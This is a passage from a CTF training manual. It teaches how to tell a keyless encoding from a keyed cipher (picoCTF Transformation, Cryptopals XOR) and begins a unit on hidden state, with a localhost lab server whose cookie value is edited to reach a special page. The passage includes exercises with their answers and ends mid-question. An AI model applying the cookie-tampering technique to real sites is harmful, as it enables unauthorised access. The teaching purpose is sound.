**Evidence that kills it:** the first character is code point 28777, which is hex `0x7069`, which is the two bytes `0x70 0x69` and spells `pi` in ASCII (the writeups work out 28777 as the packed form of "p" and "i"). A cipher with a secret key does not give back readable text from two arithmetic operations. The blob had a built-in way back to plain text the whole time. [github](https://vivian-dai.github.io/PicoCTF2021-Writeup/Reverse%20Engineering/Transformation)[qiita](https://qiita.com/housu_jp/items/e391e125bf10f66e474b)

**Misconception it corrects:** "Unreadable and dense-looking means encrypted."

**Time lost if you miss it:** unbounded, because you are searching for a key that does not exist. **Time to catch it:** about 5 minutes, using the test below.

---

### Advance Organizer

Chapter 2 is about the *representation layer* (how data is physically laid out) and the *encoding layer* (a reversible wrapper). Unit ch02.it01 taught you to read charset, structure and magic bytes as evidence. Unit ch02.it02 taught you to recognise esoteric-language syntax as a fingerprint. This unit adds one decision that sits between "I see a blob" and "I need a cryptographic attack": is a secret missing, or not?

Refreshers (one line each):

- **ch02.it01:** the characters used, the shape of the data, and its first bytes narrow down the encoding.
- **ch02.it02:** a restricted or odd symbol set is a fingerprint of the language or scheme.
- **CTF01:** crypto means some secret value (key, nonce, private exponent) stands between you and the plaintext.

Terms you need, pre-trained:

- **Code point:** the number Unicode assigns to a character. `A` is 65; `灩` is 28777.
- **UTF-8:** the usual way to store code points as bytes. Small numbers take 1 byte, larger ones take 2 to 4.
- **Bit shift `<< 8`:** multiply by 256, i.e. slide a number up one byte.
- **Entropy (informal):** bits of unpredictability per byte, from 0 to 8. Short samples can never score high, because the score is capped near $\log_2(n)$ for $n$ bytes.

You introduce two concepts here: the **encoding/crypto confusion signature** (what makes a keyless blob look keyed) and the **reversibility-without-key test** (the experiment that separates them).

> [!question] Entry Prediction  
> You receive `enc`, 22 CJK characters, plus a note saying "I wonder what this really is." No other files. Before reading further, commit to one first move: (a) run frequency analysis, (b) try common keys, (c) check whether the characters sit in a narrow range and whether a keyless inverse gives readable text, (d) run `binwalk`.
>
> > [!check]- Answer & Why  
> > (c). Moves (a) and (b) assume a hidden secret exists, and that assumption is exactly what is unproven. Move (c) is the cheapest experiment that can kill the crypto hypothesis outright, because it needs no secret to run. Move (d) looks for embedded files, but an artifact that `file` already calls plain UTF-8 text has nothing to carve.

---

### Intuition to Formalism (Concreteness Fading)

**Concrete.** Two coworkers hand you the same unreadable page. One typed it through a table of substitutions anyone can look up. The other locked it with a password they will not give you. The pages look equally unreadable. What differs is whether the information needed to undo them is in the room.

**Representational.** What you observe, and what falsely resembles ciphertext:

| Feature you see | Why it looks like ciphertext | What it actually shows |
| --- | --- | --- |
| Unreadable, non-linguistic text | Ciphertext is unreadable | Any wrapper is unreadable until unwrapped |
| Dense, no repeated words | Good ciphers hide structure | A packing scheme hides it too |
| High *apparent* randomness | Ciphertext fills the byte range | A **fixed alphabet** (bounded code point band) is a constraint real ciphertext lacks |
| No familiar header | No magic bytes | Raw packings have none either |

**Abstract invariant.** Name the transform's parameters. If every parameter is visible in the artifact or handed to you in the task text, the transform is an *encoding*, and you can invert it now. If some parameter must come from somewhere you cannot see, it is *crypto*.

> [!NOTE]  
> This is the **reversibility-without-key test**. It is a test of what you hold, not of how strong the scheme is. A one-byte XOR key is weak crypto but still crypto: the inverse needs a number you do not have.

---

### First-Principles Mechanism & Misconceptions

**Why the packed blob has a bounded alphabet.** The transform builds each character as `first_byte × 256 + second_byte`. ASCII bytes are below 128, so the result stays below $128 \times 256 = 32768 = $ `0x8000`. Printable ASCII flags land mostly in a band of CJK-range code points. The scheme was a lossless packing all along. It resembled ciphertext because the CJK glyphs are unfamiliar, not because anything was hidden.

**Build a known-good baseline** before touching the real artifact (established skill from this chapter). Never use a flag; use neutral text and the transform the challenge gave you.

Environment for every block below (observed): Ubuntu 24.04.5 LTS; Python 3.12.3 stdlib only; `file-5.45`; `xxd` 2023-10-25 (Debian/Ubuntu package `xxd` 2:9.1.0016-1ubuntu7.20). On Debian or Kali the commands are the same. Package versions differ, so treat byte-for-byte output as what *I* observed.

```bash
python3 - <<'EOF'
pt='hello_world_demo_text_'   # neutral stand-in, even length
a=''.join(chr(ord(pt[i])*256+ord(pt[i+1])) for i in range(0,len(pt),2))
print('blob:',a)
print('code point range: %s..%s'%(hex(min(map(ord,a))),hex(max(map(ord,a)))))
print('inverse:',''.join(chr(ord(c)//256)+chr(ord(c)%256) for c in a))
EOF
```

Observed output:

```
blob: 桥汬潟睯牬摟摥浯彴數瑟
code point range: 0x5f74..0x776f
inverse: hello_world_demo_text_
```

The inverse used only the number 256, which is visible in the transform. No key appears anywhere.

**Entropy does not rescue you.** I measured the UTF-8 bytes of an equivalent 33-byte baseline at 3.77 bits per byte (the cap for 33 bytes is about 5.04). The 34-byte Cryptopals ciphertext used below measured 3.91 (cap about 5.09). Encoded and encrypted samples score alike at this size, so entropy cannot discriminate here. A keyless-inverse test can.

```mermaid
flowchart TD
  A[Unreadable blob] --> B{Valid text in a standard encoding?<br/>file, xxd}
  B -->|yes| C{Bounded alphabet or code point band?}
  B -->|no: raw bytes| F[Keep both hypotheses; go to parameter check]
  C -->|yes| D{Can I write an inverse from what the task gave me?}
  C -->|no| F
  D -->|yes| E[Run inverse on baseline, then real blob]
  D -->|no: a value is missing| G[Keyed hypothesis: name the missing parameter]
  E --> H{Output readable?}
  H -->|yes| I[Re-triage the output as a new artifact]
  H -->|no| F
```

**Misconception 1 (Predict, Refute, Repair).**

> [!question] Predict  
> A teammate says: "`enc` has no header, no repeated structure and looks random, so it must be encrypted." Name the flaw.
>
> > [!check]- Answer & Why  
> > **Refute:** none of those three features separates encoding from crypto. A packing scheme also has no header, no visible repetition, and looks random to a reader who cannot read CJK. **Repair:** replace "looks random" with a yes/no question, "does a keyless inverse exist from what I hold?", and name the feature that fooled you (fixed alphabet plus an invertible transform).

**Misconception 2.**

> [!question] Predict  
> You tried base64, hex and base32 on a blob and all failed. A teammate concludes "encoding is ruled out, stop looking." Is that safe?
>
> > [!check]- Answer & Why  
> > **Refute:** you ruled out *named schemes*, not the *class* of keyless invertible transforms. *Transformation* is a custom packing that none of those decoders would touch. The check also never expires on outputs: every result of a decoding step is a new artifact that gets its own triage. **Repair:** keep a standing rule, "re-run artifact triage on every output," and stop only when the output is readable text or matches the flag format.

---

### Contrasting Cases

|  | Artifact | Fixed alphabet? | Missing parameter? | Keyless inverse readable? | Verdict |
| --- | --- | --- | --- | --- | --- |
| **Example A** | picoCTF 2021 *Transformation* (retired, public) | Yes, bounded code point band | None | Yes | Encoding that looked like crypto |
| **Example B** | Cryptopals Set 1 Challenge 3 (public archive) | Yes, hex characters | One key byte | No | Crypto that looked like encoding |
| **Non-example C** | Cryptopals Set 1 Challenge 6 file | Yes, base64 outer layer | Repeating key inside | Outer layer yes, inner no | Both true at once; a single verdict is the error |

Source note on C: the challenge statement describes the file as base64-wrapped ciphertext. I did not fetch it here (the sandbox network allowlist does not include cryptopals.com), so no output is shown. Verify against the archive.

Also note what the Example A copies share: independent writeups quote copies of `enc` with identical openings and different tails, which fits a fixed opening plaintext (`picoCTF{`) mapped deterministically. That fits a keyless packing, but it equally fits a fixed-key cipher. It eliminates only schemes that randomise per copy, so it supports the hypothesis without proving it. [transformation reverse engineering picoctf +2](https://logismo.github.io/posts/transformation-reverse-engineering-picoctf)

---

### Worked Example: *Transformation*

**Timebox (novice): 15 minutes. Stop and re-triage if:** 10 minutes pass with no readable output, or your inverse needs a number you cannot name.

1. **Artifact triage (3 min).** Run on a single character from your `enc` (here the first block, `灩`, since each player's full `enc` differs):

   

   ```bash
   printf '%s' '灩' | file -
   printf '%s' '灩' | xxd | head -2
   ```

   Observed:

   

   ```
   /dev/stdin: Unicode text, UTF-8 text, with no line terminators
   00000000: e781 a9                                  ...
   ```

   *Decision:* valid UTF-8 text, so this is text in a standard encoding, not raw bytes. *Rejected:* "raw ciphertext file" (random bytes would almost never form valid UTF-8 over a whole file).
2. **Charset check (2 min).** Base64, hex and base32 use only ASCII characters; CJK matches none. *Rejected:* all three named schemes.
3. **Name the transform's parameters (3 min).** The challenge text supplies the code, which takes characters in pairs. The only constants are 8 (shift) and 2 (pair size), both visible. *Accepted:* keyless hypothesis.
4. **Baseline, then inverse (5 min).** The baseline block above reproduced the transform and its inverse with no key.
5. **Check the first block against what you can predict.**

   

   ```bash
   python3 -c "c='灩'; print(ord(c), hex(ord(c)), chr(ord(c)>>8)+chr(ord(c)&0xFF))"
   ```

   Observed `28777 0x7069 pi`, matching the first two flag characters.
6. **Re-triage the output (2 min).** If the full inverse yields text that starts with the flag prefix, stop. If not, treat it as a new artifact and return to step 1.

---

### Faded Example: Cryptopals Set 1 Challenge 3

Hex string (34 bytes decoded): `1b37373331363f78151b7f2b783431333d78397828372d363c78373e783a393b3736`

Steps 1 and 2 are done for you. **Step 1:** the characters are all in `0-9a-f`, so hex; it decodes to 34 bytes with entropy 3.91, uninformative. **Step 2:** the keyless inverse. The raw bytes are not printable. Base64's decoder also accepts the hex *text* without error (hex is a subset of the base64 alphabet), but returns bytes starting `d5 bd fb df`, which are garbage. A decoder that does not raise an error has not succeeded; only readable output counts.

> [!question] Step 3 (you do it)  
> Name the missing parameter and the cheapest experiment to test it.
>
> > [!check]- Answer & Why  
> > The missing parameter is a key; this is XOR, the CTF01 signature of a secret needed. A single-byte key has only 256 values, so test all 256 and score the outputs. The score cannot be "is it printable": I observed **17** keys giving all-printable output. A crude English-letter-frequency score ranked key `0x58` first (0.68 vs 0.59 for the next), producing `Cooking MC's like a pound of bacon`. The experiment eliminates 255 keys at once because it is scored by language, not by printability.

---

### Exit Check (Unassisted Production)

> [!question] 1. Mechanism recall  
> State the reversibility-without-key test in one sentence, and name the two features that made *Transformation* resemble ciphertext.
>
> > [!check]- Answer & Why  
> > Test: list the transform's parameters; if all are visible in the artifact or task text, it is an encoding, and if one is missing it is crypto. Features: a fixed alphabet (code points bounded below `0x8000`) and an invertible transform (shift by 8 bits, pair characters). Both look random to a reader but need no secret to undo.

> [!question] 2. Discrimination  
> Artifact P: 30 characters, all in the range `a`-`p`, no key mentioned. Artifact Q: a blob where every code point is below `0x8000` and the challenge gives the packing code. Which is more likely keyless, and what single fact decides?
>
> > [!check]- Answer & Why  
> > Q is keyless: its parameters are visible. P is undecidable from these facts alone; the deciding fact is whether the task text or code supplies every parameter (a restricted alphabet does not prove it is keyless).

> [!question] 3. Novel transfer  
> picoCTF 2021 *New Caesar*, as I recall the statement (verify against the archive; not fetched here): ciphertext written in a 16-letter alphabet `a`-`p`, with a note hinting there is no key. A writeup in the search results shows a single-letter key. What are the two layers, and what limits your search?  
> [ctftime](https://ctftime.org/writeup/26979)
>
> > [!check]- Answer & Why  
> > [Unverified details.] Outer layer: a keyless 16-symbol encoding (4 bits per letter, so two letters per byte). Inner layer: a shift cipher with a hidden key. The key is a single letter from the same 16-letter alphabet, so the key space is 16, small enough to try all values and score each by readability, exactly as in the faded example. It is a layered case like Non-example C.

> [!question] 4. Spiral link  
> (ch02.it01 / ch01.it02) Why could charset alone not separate hex text from base64 text in the faded example, and what does that say about representation versus encoding?
>
> > [!check]- Answer & Why  
> > Hex's alphabet is a subset of base64's, so a base64 decoder accepts hex text and returns different bytes. Alphabet size narrows candidates but only the decoded output's readability confirms one. This is the representation-versus-encoding point: the string's *surface* (what characters it uses) is separate from the *content* it wraps, so you check the content.

---

### Retention Anchors

- **Primitives:** fixed alphabet, invertible transform, missing parameter, keyless inverse.
- **Causal edges:** all parameters visible, so encoding; one parameter missing, so crypto; decoder raising no error does not mean success; every output is a new artifact.
- **Refuted:** "unreadable means encrypted"; "encoding ruled out means stop checking"; "printable output means the right key".
- **Procedure card:** 15 minute timebox. Stop and re-triage if 10 minutes pass with no readable output or your inverse needs an unnamed number. Dead-end budget: two.
- **Next:** ch03.it01 treats state as a hypothesis class.

## Chapter 2 Synthesis: Representation and Encoding in Practice

The chapter reduces to one loop: **observe, form hypotheses, run the cheapest test that splits them, then observe the new artifact.** What changes between units is what you recognize (a wrapper, a program, a record layout, or a missing parameter) and which test splits the hypotheses.

### Cross-Unit Mental Model Map

```mermaid
flowchart TD
    A["Unknown artifact"] --> B["Triage: file, first bytes, distinct characters, length, layout"]
    B --> C{"What does the evidence suggest?"}

    C -->|"Wrapper alphabet, repeated tokens, signature"| D["Encoding or container layer"]
    C -->|"Program-like symbols and layout"| E["Language or esolang"]
    C -->|"Structured binary with no known signature"| F["Custom format"]
    C -->|"Random-looking or unreadable"| G["Check signatures and visible parameters"]

    D --> D1["Apply the inverse transform"]

    E --> E1["Identify the language"]
    E1 --> E2["Run it, or write a minimal interpreter, in an isolated container"]

    F --> F1["Build a baseline pair: change one property"]
    F1 --> F2["Compare and record field evidence and status"]
    F2 -->|"Fields still open"| F1
    F2 -->|"Parser built"| F3["Parse the real file and consume it exactly"]

    G -->|"All parameters visible or recoverable"| D1
    G -->|"A required parameter is missing"| H["Treat as crypto: look for the parameter"]

    D1 --> V{"Does the output show new structure?"}
    E2 --> V
    F3 --> V

    V -->|"Yes, and not the goal yet"| A
    V -->|"Yes, goal reached"| Z["Done"]
    V -->|"No"| R["Reject the hypothesis and re-triage within the dead-end budget"]
    R --> B
```

### Side-by-Side Discrimination Table

| Confusable pair | Choose A when | Choose B when | Splitting test | Failure mode |
| --- | --- | --- | --- | --- |
| **A:** Encoding / **B:** Encryption | The inverse needs no unknown value | A required parameter, such as a key, is missing | Try to write the inverse and list every number it needs | Calling data "encrypted" because it looks random |
| **A:** Data wrapper / **B:** Esolang program | Alphabet and grouping match a representation | Symbols and layout match a language's syntax | Count distinct characters, check line structure, test the matching decoder or interpreter | Reading letters and digits as automatic Base64 |
| **A:** Esolang / **B:** Obfuscated mainstream code | The language's own spec explains the symbols | A mainstream parser accepts the file | Syntax-check with the candidate parser without executing | Treating one parser's failure as ruling out every mainstream language |
| **A:** Known format / **B:** Custom format | A signature and structure agree with a documented type | `file` says `data` and signature checks find nothing useful | Check the first bytes and later offsets before reverse engineering | Rebuilding a known format by hand, or trusting a signature alone |
| **A:** Differential analysis / **B:** Static guessing from one dump | You can feed the producer controlled inputs | You have only the sample, so claims stay inferred or open | Name the input change that would disprove the proposed layout | Promoting a tidy pattern to a confirmed field |
| **A:** Identify and run / **B:** Hand tracing | An interpreter exists or the spec is small enough to implement | You need to inspect a specific step after the spec is known | Look up the whole instruction set first | Guessing opcodes with no way to check each guess |
| **A:** Decoder ran / **B:** Layer solved | Only shows the input was accepted | Output has new, checkable structure | Inspect the output as a fresh artifact | "Exit status 0" or "some printable text" counted as success |

### Interleaved Practice Set

Decide what kind of problem each one is before choosing a tool.

> [!question] Practice 1: The decoder that did not complain  
> You receive this string:
>
> `MzkuM3gfo29eK2SaLJyhsD==`
>
> Its length is 24 and it ends in `==`. A Base64 decoder accepts it without error, but the output begins `39.3x` and continues with unreadable bytes. A teammate says, "It is valid Base64, so the result must be encrypted." What do you do?

> [!check]- Answer & Why  
> Do not accept either conclusion yet. The decoder accepting the input shows only that the syntax is legal. The output has not shown convincing new structure.
>
> A cheap competing hypothesis is a letter substitution applied **after** Base64 encoding. ROT13 leaves digits and `=` unchanged and keeps letters as letters, so the Base64 shape survives.
>
> 1. ROT13 gives `ZmxhZ3tsb29rX2FnYWlufQ==`
> 2. Base64 decoding gives `flag{look_again}`
>
> ROT13 is a fixed, keyless inverse, so no secret parameter is involved. The lesson is that a matching charset does not prove your layer order is complete.

> [!question] Practice 2: Seven symbols, then something else  
> A line-structured ASCII file uses only `+ - < > [ ] .`. Running it with a suitable interpreter in a disposable no-network container prints:
>
> `5a6d78685a3374775a575673583246755a4639736232397266513d3d`
>
> Which clues identify the first layer, and what comes next?

> [!check]- Answer & Why  
> The seven-symbol alphabet and program layout point to **Brainfuck** (this program never uses the input instruction `,`). Running it tests that hypothesis.
>
> The output is a **new artifact**, so triage again:
>
> 1. It has 56 characters, an even number, all in `0-9a-f`. Hex-decode it to get `ZmxhZ3twZWVsX2FuZF9sb29rfQ==`.
> 2. That has a Base64 alphabet, a length divisible by 4, and padding. Decode it to get `flag{peel_and_look}`.
>
> Hex characters also belong to the Base64 alphabet. The narrower alphabet and pairwise grouping make hex the better first test.

> [!question] Practice 3: One byte moved  
> A converter turns images into an unknown format. You make two one-row, solid-red inputs that differ only in width: 4 pixels and 8 pixels. The outputs have equal length, and `cmp -l four.bin eight.bin` prints:
>
> `4 4 10`
>
> Where is the change in `od -A d` terms, what are the values, and what can you claim?

> [!check]- Answer & Why
>
> - `cmp -l` counts positions from 1, so position 4 is **offset 3** in `od -A d`.
> - It prints byte values in octal, so `4` and `10` are decimal **4 and 8**.
> - The byte follows the width. It could be a **run length** or a **width field**, and this pair cannot separate the two.
>
> Split them with an 8-pixel row made of 4 red pixels followed by 4 blue pixels. Run-length records predict two counts of 4. A width field predicts that 8 is still stored in the header.
>
> Then test a long solid run, such as 300 pixels, to see whether a one-byte count splits into several records, widens, or carries a flag. Until then the field's status is **inferred**.

> [!question] Practice 4: Three "unreadable" files  
> Choose the first move for each.
>
> - **A:** A binary file begins `1f 8b 08`.
> - **B:** A short text file uses a large range of symbols, and the mainstream parsers you tried reject it.
> - **C:** A script shows that a blob was XORed with a repeating key read from an environment variable. You do not have the variable's value, and you know nothing about the plaintext.

> [!check]- Answer & Why
>
> - **A: Container layer.** The bytes are a gzip signature with the deflate method. Confirm with `file`, decompress with a size limit, and triage the output. High randomness in compressed data does not indicate encryption.
> - **B: Possible golfing language.** Density plus a large alphabet is a cue, not proof. Research candidate languages and run one in an isolated container. Rejection rules out only the parsers you tried. This cue was not demonstrated on a solved CTF example in this chapter, so treat it with extra caution.
> - **C: A crypto problem as it stands.** The algorithm is visible but a required parameter is missing. Look for where the key comes from or what is known about the plaintext. XOR being invertible does not make this keyless.

### Novel Transfer Challenge

> [!question] The chime file  
> A challenge gives you `chime.txt`, containing only the words `tik`, `tok`, `ding` and `dong`, separated by spaces. The total word count is divisible by 4. It begins:
>
> `ding dong tok tok tik ding tik tok ding ding tik ding`
>
> You also receive `packer`, a program that produces the custom file format hidden somewhere inside the challenge. No language called "chime" turns up in your search.
>
> 1. What is your leading hypothesis about the words?
> 2. How would you recover the mapping without blindly trusting it?
> 3. Is an unknown mapping enough to call this encryption?
> 4. After unwrapping, `file` reports only `data`. What next?

> [!check]- Answer & Why  
> **1. Four symbols suggest two bits each.** Four words then make one byte, which agrees with the divisible word count. This is a hypothesis: an unfamiliar word list could also be a small invented language.
>
> **2. Use a signature as a crib.** Test gzip (`1f 8b 08`), taking the most significant bit pair first.
>
| Byte | Bit pairs | Observed words |
| --- | --- | --- |
| `1f` | `00 01 11 11` | ding dong tok tok |
| `8b` | `10 00 10 11` | tik ding tik tok |
>
> This gives `ding=00`, `dong=01`, `tik=10`, `tok=11`. Repeated words agree with their earlier assignments.
>
> The third group is a check you did not use to build the mapping. `08` is `00 00 10 00`, which predicts **ding ding tik ding**, and that matches. Taking the least significant pair first fails immediately, because `ding` and `dong` would both have to mean `11`.
>
> A signature match is still not the finish line. Decode the whole file and require gzip decompression to succeed, including its integrity check, with an output size limit.
>
> **3. No.** There are only 4! = 24 mappings for a chosen bit order, and structural evidence can select one. The missing choice is small and recoverable. If the mapping step were instead combined with an unavailable secret key, the classification would change.
>
> **4. Switch to differential analysis.**
>
> - Check for signatures at later offsets before deciding the whole thing is custom.
> - Run `packer` only in a disposable no-network container, since it is an unknown program.
> - Build the smallest accepted input, then change one property at a time.
> - Record each field with its evidence and status: confirmed, inferred or open.
> - Force edge cases such as long values and set flags, because record lengths may change.
> - Write a parser that consumes the real file exactly, then triage its output again.
>
> **The synthesis:** the odd vocabulary is a representation problem, the signature supplies evidence, the mapping is tested against bytes it was not built from, and the inner `data` calls for a different method. Each layer earns its own hypothesis.

**Next:** ch03.it01 adds **state** as a class of hypothesis.


# State and Timing as Hypothesis Classes

## Stateful Puzzles: Save States, Replay, and Hidden Persistence

## Stateful Puzzles: Save States, Replay, and Hidden Persistence

### Advance Organizer

**Where this fits.** You can already build a *hypothesis set* (a short list of structural guesses about what a challenge is) and pick a *discriminating experiment* (one cheap action whose result rules some guesses out). Ch01.it03 gave you three behavioral dimensions: **state** (behavior depends on what happened before), **timing** (behavior depends on when or how long), and **semantics** (inputs mean something other than their surface form). This unit zooms in on **state** only.

**The problem it solves.** You send the same input twice and get different answers. A tempting conclusion is "this is random." Often it is not. The challenge is *remembering* something between your requests, and the answer depends on what you have already done.

**Three terms introduced here** (each defined at first use):

| Term | One-line meaning |
| --- | --- |
| **Persistent hidden state** | Information the challenge keeps between your interactions that you cannot see directly |
| **Replay / save-state probing** | Re-sending a recorded earlier interaction (or restoring an earlier saved piece of state) to see whether the same answer comes back |
| **State-reset test** | Deliberately wiping or withholding the state, then repeating one input to see whether the behavior changes |

**Scope and time.** Novice time budget for the whole unit: about 45 minutes, including the lab. Everything runs with `python3` and `curl`.

---

> [!question] Entry Prediction  
> A local web service answers `GET /counter`. You run `curl localhost:8099/counter` three times in a row, with the exact same command each time. Before reading on, commit to a prediction: will you see the same text three times, or something else? Then name **two different explanations** for any difference you predict.
>
> > [!check]- Answer & Why  
> > You will see `hit 1`, `hit 2`, `hit 3`: the same command, three different answers. Two explanations fit that alone: (a) the service uses randomness, or (b) the service remembers how many times it was called. The output has a pattern (it counts up by exactly one each time), and randomness rarely counts. But one observation cannot prove it, which is why the rest of the unit is about experiments that separate (a) from (b) cheaply.

---

### Intuition to Formalism (Concreteness Fading)

#### Step 1: Concrete (a real, retired challenge)

**Artifact:** picoCTF 2021 web challenge **"Cookies"** (author: madStacks). Its live server (`mercury.picoctf.net`) is retired, so I could not re-run it. Everything below about it is **[Verified]** only in the sense that several independent public writeups agree (e.g. ctftime writeups 26965 and 27377, plus two 2025 blog writeups). It is **not** something I observed myself.

What the writeups agree on:

- The page has one input box with placeholder text `snickerdoodle`.
- Typing a random string gives "not a valid cookie," and the browser's stored *cookie* is `name=-1`.
- Typing `snickerdoodle` changes the cookie to `name=0`.
- Editing the cookie to `name=1` shows "chocolate chip," and `name=18` reveals the flag.

> **Pre-training: what is a cookie?** A *cookie* is a small `name=value` note that a website asks your browser to store, and your browser then sends it back automatically on every later request in a header line `Cookie: name=0`. A *header* is a labeled line of metadata attached to a web request. The key idea for us: **the cookie is a piece of memory that lives on the client's side**, and the server's answer depends on it.

Notice what happened: your *current input* (the page you load) does not decide the output. An earlier interaction (typing `snickerdoodle`) left a note behind, and that note decides the output.

#### Step 2: Representational (what the memory looks like over time)

(svg_diagram) Each request reads and may rewrite a hidden memory, so the same request can return different answers.

<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 640 250" role="img" aria-labelledby="t1">  
<title id="t1">(svg_diagram) Three identical requests reading and updating a hidden counter</title>  
<g fill="none" stroke="currentColor" stroke-width="1.5">  
<rect x="20" y="30" width="110" height="40" />  
<rect x="20" y="100" width="110" height="40" />  
<rect x="20" y="170" width="110" height="40" />  
<rect x="250" y="20" width="150" height="200" stroke-dasharray="6 4" />  
<rect x="270" y="60" width="110" height="30" />  
<rect x="270" y="105" width="110" height="30" />  
<rect x="270" y="150" width="110" height="30" />  
<rect x="500" y="30" width="110" height="40" />  
<rect x="500" y="100" width="110" height="40" />  
<rect x="500" y="170" width="110" height="40" />  
<line x1="130" y1="50" x2="270" y2="75" />  
<line x1="130" y1="120" x2="270" y2="120" />  
<line x1="130" y1="190" x2="270" y2="165" />  
<line x1="380" y1="75" x2="500" y2="50" />  
<line x1="380" y1="120" x2="500" y2="120" />  
<line x1="380" y1="165" x2="500" y2="190" />  
</g>  
<g fill="currentColor" font-family="monospace" font-size="13" text-anchor="middle">  
<text x="75" y="55">request #1</text>  
<text x="75" y="125">request #2</text>  
<text x="75" y="195">request #3</text>  
<text x="325" y="15">HIDDEN STATE</text>  
<text x="325" y="80">hits: 0 → 1</text>  
<text x="325" y="125">hits: 1 → 2</text>  
<text x="325" y="170">hits: 2 → 3</text>  
<text x="555" y="55">"hit 1"</text>  
<text x="555" y="125">"hit 2"</text>  
<text x="555" y="195">"hit 3"</text>  
</g>  
</svg>

The dashed box is the part you cannot see. The *same* request text on the left produces three different answers on the right because the box in the middle changed between them.

#### Step 3: Abstract invariant

> **Rule.** If output $= f(\text{input}, S)$ where $S$ is information kept between interactions, then two identical inputs can give different outputs whenever $S$ differs. To test for $S$, change *only* $S$ (reset it, withhold it, or restore an earlier copy) and hold the input fixed.

- **Persistent hidden state** is any such $S$ that survives from one interaction to the next and is not shown to you.
- **Replay / save-state probing** means you restore an earlier $S$ (or re-send a recorded interaction) and check whether the old output returns.
- **State-reset test** means you remove $S$ and check whether the behavior returns to a known baseline (the *known-good baseline* from your earlier triage checklist).

---

### Worked Example: the lab service, step by step

**Why a lab replica?** The original "Cookies" server is gone, and the rules for this manual require commands you can actually run. So I wrote a small stand-in service and ran every command below myself.

> **Label: [Verified: lab replica].** `lab_state.py` is **author-written for this unit**. It is *not* the source of any retired challenge. It imitates only the mechanism that the "Cookies" writeups describe (a number in a cookie selects what the page shows; index 18 is "special"). Its "SPECIAL" string is a placeholder, not a real flag.

**Environment actually used:** Ubuntu 24.04.5 LTS sandbox, Python 3.12.3, curl 8.5.0. **[Unverified on Debian/Kali]:** the script uses only the Python standard library and curl, so on Debian or Kali you would run `sudo apt-get install -y python3 curl` and the commands are identical, but your version numbers will differ.

Save as `lab_state.py`:

```python
# LAB REPLICA (author-written, NOT the original challenge source).
import json, os, random
from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import urlparse, parse_qs
STATE = "/tmp/lab_state.json"
NAMES = ["snickerdoodle"] + ["cookie%d" % i for i in range(1, 18)] + ["SPECIAL"]
def load():
    try: return json.load(open(STATE))
    except Exception: return {"hits": 0}
class H(BaseHTTPRequestHandler):
    def log_message(self, *a): pass
    def send(self, body, cookie=None):
        self.send_response(200)
        if cookie is not None: self.send_header("Set-Cookie", cookie)
        self.end_headers(); self.wfile.write((body + "\n").encode())
    def do_GET(self):
        u = urlparse(self.path)
        if u.path == "/search":
            q = parse_qs(u.query).get("q", [""])[0]
            if q == "snickerdoodle": self.send("valid cookie", "name=0")
            else: self.send("not a valid cookie", "name=-1")
        elif u.path == "/check":
            c = self.headers.get("Cookie", "")
            v = dict(p.strip().split("=", 1) for p in c.split(";") if "=" in p).get("name", "-1")
            try: i = int(v)
            except ValueError: i = -1
            self.send("page: " + NAMES[i] if 0 <= i < len(NAMES) else "page: invalid")
        elif u.path == "/counter":
            s = load(); s["hits"] += 1; json.dump(s, open(STATE, "w"))
            self.send("hit %d" % s["hits"])
        elif u.path == "/roll":
            self.send("roll %d" % random.randint(1000, 9999))
HTTPServer(("127.0.0.1", 8099), H).serve_forever()
```

Start it in a terminal with `rm -f /tmp/lab_state.json; python3 lab_state.py &`, then probe it.

**Step A. Repeat the identical request.**

```bash
for i in 1 2 3; do curl -s localhost:8099/counter; done
```

Observed output:

```
hit 1
hit 2
hit 3
```

*Decision and rationale:* The trigger artifact is "same input, different output, with a visible monotonic pattern." The alternative I am holding open is "randomness." I am not rejecting it yet. I am choosing an experiment that separates the two.

**Step B. Run the state-reset test on the cookie-style endpoint.**

```bash
curl -s localhost:8099/check; curl -s localhost:8099/check
rm -f jar
curl -s -c jar "localhost:8099/search?q=snickerdoodle"
curl -s -b jar localhost:8099/check
curl -s localhost:8099/check
```

Observed output:

```
page: invalid
page: invalid
valid cookie
page: snickerdoodle
page: invalid
```

Here `-c jar` tells curl to *save* the cookie into a file and `-b jar` tells it to *send* it back. Using `-b jar` is replay (the saved state comes back). Omitting it is the reset (no state is sent).

*Causal reading:* The identical URL `/check` gave `page: snickerdoodle` with the saved cookie and `page: invalid` without it. Only the state differed, so the state is the cause. That is a discriminating experiment: one hypothesis ("the answer depends on a client-held note") predicts exactly this, and "the answer depends only on the URL" predicts the opposite.

**Step C. Edit the state.**

```bash
curl -s -H "Cookie: name=18" localhost:8099/check
```

Observed output: `page: SPECIAL`. This mirrors what the retired challenge's writeups report for `name=18`.

**Time budget for Steps A to C:** about 15 minutes for a novice. **Stop and re-triage if:** the saved-cookie and no-cookie answers are identical. Then client-held state is not your explanation, and you should move to the next hypothesis rather than keep editing cookie values.

---

### First-Principles Mechanism & Misconceptions

#### Where can state live?

Behavior that "remembers" has to store the memory somewhere. There are only a few places, and each one has a different reset behavior:

| Where the memory lives | Example in this unit | Does *restarting the program* clear it? | Does *withholding it from the request* clear it? |
| --- | --- | --- | --- |
| Client side (sent back with each request) | the `name=` cookie | n/a (the server holds nothing) | **Yes** |
| Server process memory | a variable inside a running program | **Yes** | No |
| Server disk or database | `/tmp/lab_state.json` | **No** | No |
| Something outside both (another service, a cache) | [Inference] possible in bigger challenges | depends | depends |

This table is the reason a single "reset" is not one action. **Which reset you pick tests which row.**

#### Misconception 1: "Any unexpected output change means the code is non-deterministic."

**Predict.** Look at the lab's `/roll` and `/counter` side by side. Before the answer below, predict: if you delete the saved state before each call, which endpoint keeps changing?

> [!question] Predict  
> Run `/roll` three times, then run `/counter` three times, and for each ask: "does this output depend on anything *I* could reset?"
>
> > [!check]- Answer & Why  
> > Observed in the lab: `/roll` returned `roll 6317`, `roll 3450`, `roll 4175`, three unrelated numbers with no pattern and no dependence on any note or file. `/counter` returned `hit 1`, `hit 2`, `hit 3`, and when I deleted `/tmp/lab_state.json` the next call returned `hit 1` again (Step D below). A change that *can be undone by resetting something* is state. A change with no resettable cause is the candidate for randomness. (A careful method for separating these two cases comes later in the course; for now, use only the reset.)

**Refute.** Step A alone had the right *shape* for state (+1 each time) but could not prove it. Step D proves it.

**Repair.** "The output changed" is not evidence for non-determinism. It is evidence that **something other than the current input matters**. Your next move is to find what that something is.

#### Misconception 2: "Restarting the challenge always clears all relevant state."

> [!question] Predict  
